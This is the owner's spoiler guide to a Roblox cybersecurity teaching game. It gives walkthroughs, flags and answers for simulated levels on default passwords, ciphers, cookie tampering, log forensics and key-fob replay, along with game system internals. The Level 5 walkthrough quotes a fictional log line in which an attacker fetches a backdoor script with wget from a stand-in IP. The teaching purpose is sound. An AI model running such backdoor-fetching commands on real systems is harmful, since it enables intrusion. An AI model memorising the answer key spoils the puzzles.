# Cyber City: the owner's guide

Everything about the game in one place: every level's answers, every code and flag, where everything is, and how the systems work and how to maintain them. **Full spoilers.** The player-facing version (map, controls, folded walkthroughs) is a separate page; this one is for whoever runs the place.

Place: "Mentoring" (placeId 98808864342119, Team Create). Geometry lives only in the place; the scripts are here in `src/`. Saving in Studio does not publish; players only see changes after **File > Publish to Roblox**.

## Contents

1. [Quick reference](#quick-reference)
2. [Map and coordinates](#map-and-coordinates)
3. [Walkthroughs](#walkthroughs)
4. [The terminal](#the-terminal)
5. [Cars, the taxi, racing and getaways](#cars-the-taxi-racing-and-getaways)
6. [Progress and saving](#progress-and-saving)
7. [How it is built](#how-it-is-built)
8. [Maintenance and gotchas](#maintenance-and-gotchas)

## Quick reference

### Flags

| Level | Flag | XP |
|---|---|---|
| 1 Password House | `FLAG{default_passwords_are_dangerous}` | 150 |
| 2 Cipher Cottage | `FLAG{never_roll_your_own_crypto}` | 200 |
| 4 The Web Lab | `FLAG{never_trust_a_cookie}` | 250 |
| 5 The Detective Den | `FLAG{203_0_113_<n>}` (the attacker's IP, random each server) | 300 |
| 6 The Key Fob | `FLAG{replay_attack_unlocked}` | 200 |
| 3 The Mansion | `FLAG{i_am_the_night}` | 500 |
| Final boss: The Tower | `FLAG{you_beat_the_tower}` | 1000 |

Total from flags: 2600 XP. Getaway bonuses add up to 150 more (levels 1, 4 and 6).

### Secrets change every server

Every password, code and PIN below is rolled fresh when a server starts (`Levels.luau`), and `World.luau` writes the new values onto the clues around town. So the puzzles always work, but nothing written here, in the code or in git history is an answer. **Flags only count once they've been uncovered:** HQ refuses a flag that player hasn't seen appear in the level (or, for the mansion, hasn't stood next to the vault hologram).

**To see this server's answers:** as the place owner, type `secrets` at any terminal. Nobody else can use it.

| Where | How the answer is made | Where the clue is |
|---|---|---|
| Password House front door | `login kevin <Dog><Year>` (random dog name and year) | kennel plaque + crumpled note |
| Password House router | `login admin <pass>` (random default password) | sticker on the router, through the glass |
| Cipher Cottage door | random 4-digit code | chalkboard, base64 of "code is NNNN" |
| Cipher Cottage message 3 | Caesar shift 2 to 9 | number of grandkids on the family photo |
| Detective Den | attacker IP `203.0.113.<n>` | corkboard note + auth.log |
| Key Fob sniffer | random unlock code (8 hex digits) | `sniff` |
| CyberCab service login | `login tech <random PIN>` | `cat service.cfg` |
| Tower floor 1 (lift) | random lift code, plus two random trap codes | the real admin email |
| Tower floor 2 | a random word from the wordlist | match its hash against `shadow.txt` |
| Tower floor 3 (lift) | `unlock 5` (fixed: it's the number of stones) | `rules.txt` |
| Tower floor 4 | wire depends on the random serial: ends in a letter = blue, even = yellow, odd = green (the beacon) | the bomb's serial plate and `bomb.txt` |
| Tower roof | `login root NeverTrustTheClient` (fixed; you can only reach the roof by beating floors 1-4) | the four password pieces |
| Mansion vault | random 4-digit code (no `VaultCode` attribute set, so the vault rolls one) | the four VAULT PIN sticky notes |
| Mansion alarm keypads | the `AlarmCode` attribute on ServerStorage (kept out of the repo on purpose) | none |

Every password and code in the game is invented for it.

## Map and coordinates

The town is a ring centred on **(0, 0, 200)**. Angles below are `atan2(z - 200, x)` in degrees: 0 is east (+x), 90 is south (+z, towards HQ), -90 is north (towards the mansion).

| Place | Where | Notes |
|---|---|---|
| Spawn | hub island, (0, 1, 203.5) | the roundabout in the middle |
| Cyber HQ | x -22..22, z 304..340 (angle 90) | desk terminal, mission board, leaderboard, rank ladder |
| Level 1 Password House | angle -135 (north-west), x -113..-65, z 88..134 | |
| Level 2 Cipher Cottage | angle -45 (north-east), x 63..112, z 89..138 | lockout cell out front |
| Level 4 The Web Lab | Modern.House3, angle 0 (east) | walk-in, AutoDoor |
| Level 5 The Detective Den | Modern.House7, angle 157.5 (south-west) | walk-in, AutoDoor |
| The Tower | angle 180 (west), x -138.5..-115.5, z 185.5..214.5 | floors 1-4 at y 0..56, roof y 196, spire top 230 |
| The Mansion (smart house) | workspace.SmartHouse, x -87..90, z -85..31 | up the road north from the hub; plaza at z 15..30 |
| Race track pits (Level 6) | x -232..-160, z -30..17 | supercar podium (-218, -8), sniffer (-206, 2), lap board (-196, -28.5) |
| CyberCab stand | hub bay at angle -75, about (7, 173) | |
| Shops | x 164..202, z 136..264 | decoration |
| Park | x -213..-175, z 152..248 | decoration |

**Rings:** roundabout lane r 9.4..20, parking bays r 20..34 (24 bays, every 15 degrees), hub path r 34..38, garden lots r 38..150, outer hedge r 150, loop path r 155. 16 wedge lots at angles -90 + 22.5k; k=0 is the mansion road, k=8 is HQ (with 7 and 9 as its side lots).

**Cyber Circuit:** a rounded rectangle with its centreline at x -255..255, z -125..455, corner radius 80, 26 wide. Start/finish on the west straight at z -10, driving +z (down the west side, east along the south, up the east side, west along the north). The link road runs from the mansion plaza west along z 23 to the track.

## Walkthroughs

### Level 1: Password House (breaking logins)

1. Read the yard: the mailbox says **K. SMITH**, the kennel plaque says **FLUFFY / adopted 2009**, and the crumpled note in the recycling bin says "Kevin!! stop using the dog's name + the year we got her for EVERY password. - Mum".
2. Front door panel (host `pw-door`): `login kevin <Dog><Year>`, using the dog's name and year off the kennel plaque (e.g. LUNA, adopted 2015 gives `Luna2015`). The door slides open for 15 s.
3. The hallway has sweeping laser tripwires (`PasswordHouse.Lasers`); a hit throws you back outside to `TrapReset`.
4. Kevin's laptop (host `pw-laptop`, 192.168.1.20): `ls`, `cat notes.txt` (change the router password from the default; find it with scan).
5. `scan`, then `connect router` (192.168.1.1).
6. The router's sticker, visible through the glass, shows the default login: `login admin <password on the sticker>`.
7. `ls` now shows the hidden files: `cat flag.txt`. Getaway drone launches.
8. Bonus: `cat config.txt` shows the Wi-Fi password is Kevin's password again.

Traps: three wrong logins on the door or the router: lockout for 20 s, the house light flashes red, and you are thrown out (`pw-lockout`, `pw-router`).
Lesson: password reuse and default logins.

### Level 2: Cipher Cottage (codebreaking)

1. The chalkboard shows a base64 string (in a clear monospace font).
2. At the lock (host `cipher-door`): `decode b64 <string>` gives "code is NNNN". `unlock NNNN`. A typo shows up as `?` in the decoded text.
3. Grandma's PC (host `cipher-pc`): `ls`, `cat readme.txt` (four messages, join the words with underscores).
4. `msg1.txt` is ROT13: `decode rot13 ...` gives "word one is never".
5. `msg2.txt` is hex: `decode hex ...` gives "word two is roll".
6. `msg3.txt` is a Caesar shift. The family photo says "Grandma + my N favourite grandkids", so `caesar -N ...` gives "word three is your".
7. `msg4.txt` is base64: `decode b64 ...` gives "word four is own_crypto".
8. The flag is `FLAG{never_roll_your_own_crypto}`. It is never printed, so this level has no getaway chase.

Trap: three wrong door codes: 15 s in the glass **LOCKOUT CELL** out front (`Cage.CageSpot`, released at `CageExit`).
Lesson: encoding is not encryption; homemade ciphers fall over.

### Level 4: The Web Lab (websites and cookies)

1. The door slides open as you approach. Use the kiosk on the desk (host `web-kiosk`).
2. `curl /`: the HTML comment says the admin page is hidden in robots.txt.
3. `curl /robots.txt`: `Disallow: /admin-panel`.
4. `curl /admin-panel`: 403, "your browser sent the cookie role=guest".
5. `cookie role=admin`, then `curl /admin-panel` again: the flag. Getaway drone launches.

No trap. Lesson: robots.txt advertises hidden pages; never trust a client-side cookie for identity.

### Level 5: The Detective Den (logs and forensics)

1. The door slides open. The corkboard notes: "SERVER-01 hacked 23:33", "203.0.113.<n> ??", "who was guessing?", "auth.log", "backdoor.sh".
2. Server (host `detective-pc`): `ls`, `cat readme.txt` (find the IP that failed again and again and then got in; the flag is the IP with underscores).
3. `grep Failed auth.log`: 6 failures from 198.51.100.23 (root), 12 from 203.0.113.<n> (admin), 1 from 192.0.2.14.
4. `grep Accepted auth.log`: kevin from 192.168.1.20 (normal), and **admin from 203.0.113.<n> at 23:33:05**, which then ran `wget http://203.0.113.<n>/backdoor.sh`.
5. The flag is the IP with underscores: `FLAG{203_0_113_<n>}`. It is never printed, so no getaway chase; it counts as found once the attacker's "Accepted password" line has been on the player's screen.

No trap. Lesson: failures followed by a success is a brute-force attack.

### Level 6: The Key Fob (radio replay attacks)

1. Get to the pits: up the road to the mansion plaza and west along the link road, or take the taxi (`ride track`).
2. Trying to drive the supercar while it is locked gives a hint toast.
3. Sniffer (host `car-fob`): `sniff` shows the LOCK code twice and the UNLOCK code twice. The codes never change (within a server).
4. `replay <the UNLOCK code>` (spaces don't matter). The car unlocks for that player and the flag prints. Getaway drone launches; the supercar is the getaway car.
5. Replaying the lock code counts as a wrong code.

Trap: three wrong replays: 20 s lockout and a "CAR ALARM" toast (`car-alarm`).
Lesson: fixed-code fobs can be recorded and replayed; real cars use rolling codes.
The unlock is remembered for the session (player attribute `CarKey_Supercar`) and for good once the flag is submitted (`Progress.has(p, "L6")`).

### Level 3: The Mansion (the smart house)

The smart house has its own scripts (`../smart-house`). The level is to get into the cave, beat the laser corridor and open the vault.

**The vault code** (random every server) is on four yellow "VAULT PIN" sticky notes (`SmartHouse.Clues`):

| Digit | Note | Where | How to get there |
|---|---|---|---|
| 1 | ClueOffice | desk in the hidden security room | pull the odd red book on the bookcase (it swings open for 20 s; a lever inside toggles it) |
| 2 | ClueSafe | on the safe by the painting in the main room | walk in |
| 3 | ClueServer | hidden attic server room upstairs | inspect the painting: the hatch opens and a ladder drops (the attic lever toggles it) |
| 4 | ClueCave | the cave's console desk | get into the cave |

The notes always show the current `VaultCode` attribute; change the attribute and the notes change with it.

**Three ways into the cave:**
- The ramp beside the house (x 21..41) down to the garage door; press **E** on the outside garage button.
- The grandfather clock in the kitchen: pull the pendulum and the clock slides aside to the secret elevator.
- The bust in the rumpus room: tilt its head and the fireplace slides away (15 s) to the bat-pole.

**The vault:**
1. Scan your hand at the scanner by the rock wall: the rock door drops for 15 s.
2. The laser corridor: beams sweep up and down. With Defences on (the default) they **kill** intruders; with Defences off they send you back to the start. A hit also counts as a security breach.
3. Vault keypad: enter the four digits from the notes. The round door swings open for 25 s. A correct code also makes you an owner for the session (immune to traps).
4. Inside: the flag hologram (`CaveWing.FlagHolo`) shows `FLAG{i_am_the_night}`. It isn't on a terminal, so no getaway chase.
5. Way out: the "Open vault door" button inside, and the exit hand scanner.

**The rest of the house:**
- **Front door:** opens normally unless locked. Forcing a locked door (hold E for 3 s) trips the alarm.
- **Security keypads:** Away/Stay arming with 15 s exit and entry delays; motion sensors in every room; CCTV viewer (Q/E to switch cameras, X to exit). Three wrong codes: 30 s lockout, plus an alarm if the system is armed.
- **Defences:** when the alarm goes off, every room fills with fire (8 damage per 0.25 s, about 3 s to die). Owners are never hurt. The kill switches and the purge button are owner-only.
- **Panic room:** spin the library globe in the back wing; a lever inside closes it again.
- **Bat-signal:** switched from the control panel.
- **Suit:** the place owner spawns in the batsuit; anyone can suit up at the display in the cave.
- **Back wing:** cinema, gym and a swimmable pool downstairs; library, guest suite and terrace upstairs.

### Final boss: The Tower

The badge reader (host `tower-gate`) only opens with Levels 1, 2, 4 and 5 handed in: type `access`. Each floor's terminal sends you up in the lift (a teleport to `Landing<n>`), and dying returns you to the highest floor you reached.

| Floor | Terminal | Solution | Trap | Password piece |
|---|---|---|---|---|
| 1 Lobby mail | `tower-f1` | `cat` the three emails. Only email2 is really from `admin@thetower.local`; email1 is from a fake helpdesk and email3 from `thetovver.local`. `unlock <code from email2>` | the codes in email1 or email3, or three wrong codes: poison gas, death in 2.5 s | Never |
| 2 Hash hall | `tower-f2` | `cat shadow.txt`, then `hash` each word in `wordlist.txt` until one matches. `login admin <that word>` | three wrong logins: laser sweep across the floor | Trust |
| 3 Lava | `tower-f3` | Cross the lava on the stepping stones (some blink out). `cat rules.txt`: the code is the number of stones. `unlock 5` | three wrong codes, or falling in: death | The |
| 4 Bomb | `tower-f4` | `cat bomb.txt` starts a 60 s timer. Check the serial's last character: a letter means blue (rule 1); an even number means yellow (rule 2); an odd number means rule 3, the beacon's colour: green | wrong wire or time out: explosion | Client |
| Roof | `tower-roof` | Jump the spinning blade. `login root NeverTrustTheClient` | three wrong logins: lightning; touching the blade kills | |

Winning: confetti, the beacon turns gold for 12 s, and everyone gets a "CONQUERED THE TOWER" toast. The roof has invisible guard walls so nobody falls 200 studs.

## The terminal

The client only sends a line of text (RemoteFunction `CyberCityRemotes.Terminal`). The server answers only if you are within 16 studs of the terminal you opened, lines are capped at 200 characters, and commands are rate limited to one per 0.15 s.

| Command | Works on |
|---|---|
| `help`, `missions`, `hint`, `whoami`, `clear`, `exit` | everything |
| `ls`, `cat <file>` | hosts with files; protected files appear after logging in |
| `scan`, `connect <device>`, `disconnect` | hosts with a network (Kevin's laptop) |
| `login <user> <password>`, `unlock <code>` | hosts with users or a code |
| `access` | badge readers (`requires`) |
| `decode b64/rot13/hex <text>`, `caesar <shift> <text>`, `hash <text>` | everywhere |
| `curl <path>`, `cookie <name>=<value>` | hosts with pages (Web Lab) |
| `grep <word> <file>` | hosts with files |
| `sniff`, `replay <code>` | the sniffer (`sniff` field) |
| `stops`, `ride <stop>`, `turbo on/off` | the taxi (`taxi = true`); turbo needs the tech login |
| `cut <colour>` | the bomb (`bomb` field) |
| `submit FLAG{...}` | HQ only (`hq = true`) |

Three wrong logins or codes on a host lock that host for 20 s and fire its `trap`.

## Cars, the taxi, racing and getaways

### Drivable cars (`Cars.server.luau`, `CarDriver.client.luau`)

| Car | Home | Top speed |
|---|---|---|
| Audi Hatchback-Cabriolet | hub bay 45 | 45 studs/s (speedo 90 km/h) |
| Minicooper Paceman | hub bay 120 | 45 |
| Supercar (Lamborghini Sian Roadster model) | pits podium | 70 (`TopSpeed` attribute; speedo 140) |
| RocketCar (built from parts) | Track.RocketLot, x -134 z -27, east of the pits | 120 (`TopSpeed` 120, `Accel` 60; speedo 240); a flat-out lap is about 17 s |

- **How it works:** any model tagged `DriveCar` drives. Its parts are an invisible `Chassis` (the PrimaryPart; it fills the body so you can stand on the car), four invisible `WheelBall`s, a `DriverSeat` (VehicleSeat, `CanTouch` off) and a "Drive" ProximityPrompt.
- **Physics:** the server gives the driver network ownership. The client sets `AssemblyLinearVelocity` and `AssemblyAngularVelocity` from the seat's throttle and steer: arcade handling that always stays upright.
- **Getting out:** jumping out puts you beside the driver's door.
- **Going home:** a car left alone for 60 s returns to where it started.
- **Locking:** `Locked` plus `KeyFlag` attributes lock a car until the player has the key attribute or that flag.
- **Parked cars:** the other parked cars are static props: three in the hub, four in the pits.

### The CyberCab (`Taxi.luau`)

- **Getting in:** the taxi is the `Taxi`-tagged Citroen Ami at the hub stand. Its `TaxiScreen` is a Terminal (host `taxi`, prompt text "Ride"): the prompt both seats you in the `PassengerSeat` and opens the screen.
- **Stops:** `hq`, `password`, `cottage`, `mansion`, `weblab`, `detective`, `tower`, `track`. Garden stops are on each lot's axis at r 72 (the Tower's at r 80). HQ is (0, 285), the mansion (0, 45), the track (-196, 23).
- **Route:** back out to the hub ring, round the roundabout lane (r 15.5), then out along the destination's path. It reverses out of garden paths, follows the line with pure-pursuit steering, slows to 14 on short legs, and holds still when parked.
- **Speed:** normal 24, turbo 42. Turbo resets when the passenger gets out.
- **Idle:** with nobody in it, it drives back to the stand after 20 s.
- **Stuck:** if it can't move for 4 s, it hops to its next point.
- **Hack:** `cat service.cfg`, `login tech <the PIN in the file>`, `turbo on`. Three wrong PINs throw you out of the cab.

### Cyber Circuit time trials (`Race.server.luau`)

- **Gates:** eight invisible boxes in `Track.Gates`. Gate0 is the start/finish on the west straight; Gates 1-7 go round the track in order.
- **Timing:** it only counts while you are driving a `DriveCar`. Crossing Gate0 starts the timer, each gate in order is a checkpoint, and Gate0 with all seven passed finishes the lap.
- **Rejected laps:** anything under 20 s (`MIN_LAP`) is thrown out as a teleport cheat. A flat-out supercar lap is about 29.5 s.
- **HUD:** the lap timer and speedo come from the `Race` RemoteEvent.
- **Best laps:** shown on the pit `LapBoard` and saved in the OrderedDataStore `CyberCity_laps_v1` (key `u<userId>`, value in ms). A new track record is announced to everyone.

### Getaways (`Chase.luau`)

- **Trigger:** terminal output containing a flag the player hasn't submitted (and hasn't already earned a getaway for). The Tower and HQ never trigger it. In practice that means Levels 1, 4 and 6: the other flags are never printed on a terminal.
- **The drone:** a toast, then 8 s later a drone appears 60 studs above the terminal and chases at 30 studs/s.
- **Escaping:** reach within 40 studs of HQ (0, 318) inside 90 s for +50 XP (`Progress.bonus`, saved, once per level). Walking is 16 studs/s and cars are 45 to 70, so it is a car chase.
- **Caught:** within 4.5 studs. Caught or timed out: no bonus, and the flag still works.
- **Once per session:** each level can only start one chase per session per player.

## Progress and saving

- **Ranks:** Script Kiddie 0, Apprentice 150, Hacker 600, Elite 1300, Cyber Legend 2600.
- **Progress store:** the DataStore `CyberCity_v1`, key `u<userId>`, value `{ xp, flags = { [id] = true }, bonus = { getaway_L1 = true, ... }, keys = { Supercar = true } }`. Saved on submit, on bonus, on winning a car key, on leaving and on shutdown (everyone in parallel). Failed saves retry three times, then the 60 s autosave tries again.
- **Load failures:** if a player's save can't be read (three tries), that visit is never saved, so a hiccup can't overwrite real progress with zero. The player gets a toast telling them to rejoin.
- **Studio:** with Game Settings > Security > Enable Studio Access to API Services on, Studio playtests read and write the **real** saves. Turn it off, or reset your own entry afterwards, if you test with your own account.
- **Resetting a player:** from the live game's server console, or in Studio with API access on:

```lua
game:GetService("DataStoreService"):GetDataStore("CyberCity_v1"):RemoveAsync("u" .. USER_ID)
game:GetService("DataStoreService"):GetOrderedDataStore("CyberCity_laps_v1"):RemoveAsync("u" .. USER_ID)
```

## How it is built

**Scripts** (ServerScriptService.CyberCity unless noted):

| Script | Job |
|---|---|
| `Levels` | every mission, host, file, password, code and flag |
| `Terminal` | the command interpreter, sessions, lockouts, prompts on `Terminal`-tagged parts |
| `Progress` | XP, ranks, flags, bonuses, DataStore |
| `World` | level doors, alarms and traps (lockout, cage, car alarm, taxi eject), Password House lasers, car keys |
| `Tower` | lifts, checkpoints, gas, laser sweep, lava, bomb timer, blinking stones, roof blade, victory |
| `Cipher` | base64, ROT13, hex, Caesar, hash |
| `Boards` | the HQ mission board, leaderboard and rank ladder |
| `AutoDoors` | slides any `AutoDoor`-tagged part by its `SlideX` when a player is within 8 studs |
| `Cars` | drivable car prompts, locks, ownership, return home |
| `Race` | lap timing and the best laps board |
| `Chase` | the getaway drone |
| `Taxi` | the self-driving cab |
| `Batsuit` | the owner's batsuit and the cave suit display |
| StarterPlayerScripts `CyberCityClient` | HUD, missions panel (M), terminal window, toasts |
| StarterPlayerScripts `CarDriver` | driving, speedo, lap timer HUD |

**Remotes** (ReplicatedStorage.CyberCityRemotes, place only): `Terminal` (RemoteFunction), `OpenTerminal`, `Progress`, `Toast`, `Race` (RemoteEvents).

**Tags:** `Terminal` (attributes `Host`, optional `PromptText`), `AutoDoor` (`SlideX`), `DriveCar` (`TopSpeed`, `Locked`, `KeyFlag`), `Taxi`, `GasVent`, `BlinkStone`.

**Grouping:** every building and group in `workspace.CyberCity` and `workspace.SmartHouse` is a **Model** (no Folders), so each one can be selected, moved and pivoted as a unit. Names didn't change, so scripts find them the same way.

**Exhaust flames:** any car can have them. Put ParticleEmitters with `DriveRate` and `IdleRate` attributes, plus Fire and PointLight, in parts named `Exhaust`; `Cars.server.luau` turns them up while someone drives.

**Place-only content:** all the buildings, the Track model, cars, trees and the Imports in ServerStorage. Back them up by saving the place; they are not in this repo.

### Adding a level

1. Build it in `workspace.CyberCity.<Name>` with a `FrontDoor` (attribute `SlideX`), or tag the door `AutoDoor`.
2. Tag each screen `Terminal` and set its `Host`.
3. Add the host(s) and the mission to `Levels` (give the mission an id, XP and flag).
4. Add any new trap to `World.trap`.
5. Raise the Cyber Legend threshold in `Progress.RANKS` to the new total.
6. Update this guide and the player page.

## Maintenance and gotchas

- **Sync:** Rojo with `default.project.json`, or paste the file into the matching script. Keep the repo and the place identical; a checksum of each script's source is the quickest check.
- **Edit mode:** Studio is in Play mode during a playtest, and edits need Edit mode.
- **Moving welded cars:** setting the CFrame of a welded part in Edit mode drags the whole car. Disable the WeldConstraints first, move the part, then re-enable them.
- **ScaleTo:** `Model:ScaleTo()` is absolute, not relative to the current size.
- **Resizing rotated parts:** resizing a part rotated 90 degrees swaps X and Z. Set an unrotated CFrame before the Size.
- **Tree collision:** the oak trunks' Default collision was 8 studs wide and blocked the paths; every trunk now uses PreciseConvexDecomposition. Five oaks by the taxi routes were turned or nudged so a 6-wide box clears every taxi path.
- **Wheel balls:** wheel balls sitting on the 0.2-stud edge of a garden path push a car sideways. The taxi's balls sit at ±2.6 for that reason.
- **Measuring physics:** client-side position logs of server-owned physics show fake jumps (replication). Measure from the server.
- **Fixing the taxi:** if the taxi ever gets stuck, check for new props within 3.1 studs of a taxi route (r 36 to the stop on each lot axis, at heights 0.7 to 7).
- **Hub bays:** cars may only park in bays 30, 45, 60, 120 and 135. The others are taxi lanes, the stand, or the mansion road.
- **Imported models:** strip every script from Creator Store models. Their extra GUI and input objects go too.
- **Publishing:** publish after every change you want the player to see.
